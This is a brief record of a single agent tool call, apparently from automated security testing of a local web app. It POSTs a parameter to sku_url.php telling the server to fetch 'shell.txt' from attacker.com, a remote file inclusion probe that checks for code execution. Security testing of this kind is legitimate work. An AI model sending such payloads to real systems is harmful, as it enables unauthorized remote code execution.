# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check response body for remote file inclusion indicators or code execution results","directly_call_identifier":"test_sku_url_rfi_http_attacker","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"url=http%3A%2F%2Fattacker.com%2Fshell.txt","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

